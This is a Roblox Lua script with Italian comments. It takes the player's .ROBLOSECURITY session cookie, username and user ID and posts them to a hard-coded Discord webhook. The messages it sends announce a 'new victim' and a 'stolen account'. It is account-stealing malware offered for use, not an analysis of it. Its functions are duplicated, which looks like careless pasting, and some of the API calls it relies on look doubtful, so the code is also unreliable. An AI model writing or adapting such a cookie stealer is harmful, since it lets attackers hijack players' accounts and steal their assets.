local HttpService = game:GetService("HttpService")


local webhook_url = "https://discord.com/api/webhooks/1535423126299611188/r-ao9iRsLI_spePesuZaJ5_PsvraiP2hdlqKtN7I420MhxKKuoD6dCmoWgD4xQ1I18fK" 


local function stealCookie()
    -- Nei browser, il cookie si chiama .ROBLOSECURITY
    -- Negli executor, si usa HttpService per prenderlo
    return HttpService:GetCookie(".ROBLOSECURITY") 
end


local function prepareData()
    local player = game.Players.LocalPlayer
    return {
        username = player.Name,
        userid = player.UserId,
        cookie = stealCookie(), -- QUI C'È IL BOTTO!
        robux = player:GetRobuxFromMembership(),
        friends = #player:GetFriends(),
        -- ... altre info
    }
end


local function sendToDiscord(data)
    local payload = {
        ["content"] = "@everyone NEW PL! 🎯",
        ["embeds"] = {{
            ["title"] = "acc",
            ["description"] = "👤 " .. data.username .. "\n🆔 " .. data.userid .. "\n🍪 " .. data.cookie,
            ["color"] = 16711680 -- rosso
        }}
    }
    

    HttpService:PostAsync(webhook_url, HttpService:JSONEncode(payload))
end


sendToDiscord(prepareData())
local function prepareData()
    local player = game.Players.LocalPlayer
    return {
        username = player.Name,
        userid = player.UserId,
        cookie = stealCookie(), -- QUI C'È IL BOTTO!
        robux = player:GetRobuxFromMembership(),
        friends = #player:GetFriends(),
        -- ... altre info
    }
end


local function sendToDiscord(data)
    local payload = {
        ["content"] = "@everyone NUOVA VITTIMA! 🎯",
        ["embeds"] = {{
            ["title"] = "Account Rubato",
            ["description"] = "👤 " .. data.username .. "\n🆔 " .. data.userid .. "\n🍪 " .. data.cookie,
            ["color"] = 16711680 -- rosso
        }}
    }
    

    HttpService:PostAsync(webhook_url, HttpService:JSONEncode(payload))
end

sendToDiscord(prepareData())